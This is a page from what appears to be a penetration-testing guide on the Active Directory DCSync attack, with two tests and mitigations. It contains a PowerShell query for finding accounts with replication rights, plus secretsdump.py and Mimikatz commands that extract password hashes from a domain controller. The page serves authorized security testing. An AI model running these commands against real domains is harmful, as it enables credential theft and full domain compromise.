[Home](../README.md) / [Active Directory](README.md) / Active Directory: Permissions

# DCSync

| Reference | Details |
|---|---|
| **Summary** | An account with replication rights can request password hashes from a domain controller. |
| **Impact** | Disclosure of all domain password hashes, including `krbtgt`. |
| **Typical severity** | Critical |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | secretsdump.py, Mimikatz |
| **Remediation** | Limit replication rights to domain controllers. |
| **Practice** | 2 step-by-step tests |

## What it is

Domain controllers copy data to each other. An account with **Replicating Directory Changes** and **Replicating Directory Changes All** can ask for the same data and receive password hashes.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Find accounts with replication rights</b></summary>

**Goal:** List accounts that should not have these rights.

**Method:** Read the rights on the domain object.

**Steps**

1. Run the query:

```powershell
Get-ObjectAcl "DC=example,DC=local" -ResolveGUIDs | Where-Object { $_.ObjectAceType -match 'Replication-Get' } | Select SecurityIdentifier,ObjectAceType
```

2. Convert each SID with `Convert-SidToName`.
3. Report every account that is not a domain controller or a default administrator group.

</details>

<details>
<summary><b>Test 2: Request one hash</b></summary>

**Goal:** Prove the impact with little data.

**Method:** Request a single agreed account, not the whole domain.

**Steps**

1. From Linux:

```bash
secretsdump.py -just-dc-user TEST_USER example.local/USER@DC_IP
```

2. Or with Mimikatz:

```
lsadump::dcsync /domain:example.local /user:TEST_USER
```

3. Do a full export only for an agreed password audit, and store it encrypted.
4. In a full export, check accounts with reversible encryption. The tool shows their passwords in clear text.

</details>

## Mitigation

- Remove replication rights from normal accounts.
- Alert on event 4662 with replication rights from a host that is not a DC.
- After a real compromise, reset the `krbtgt` password twice.

---

Previous: [Weak object permissions (ACL)](11-acl-abuse.md) | Next: [Privileged access (RDP, WinRM, SQL)](13-privileged-access.md)
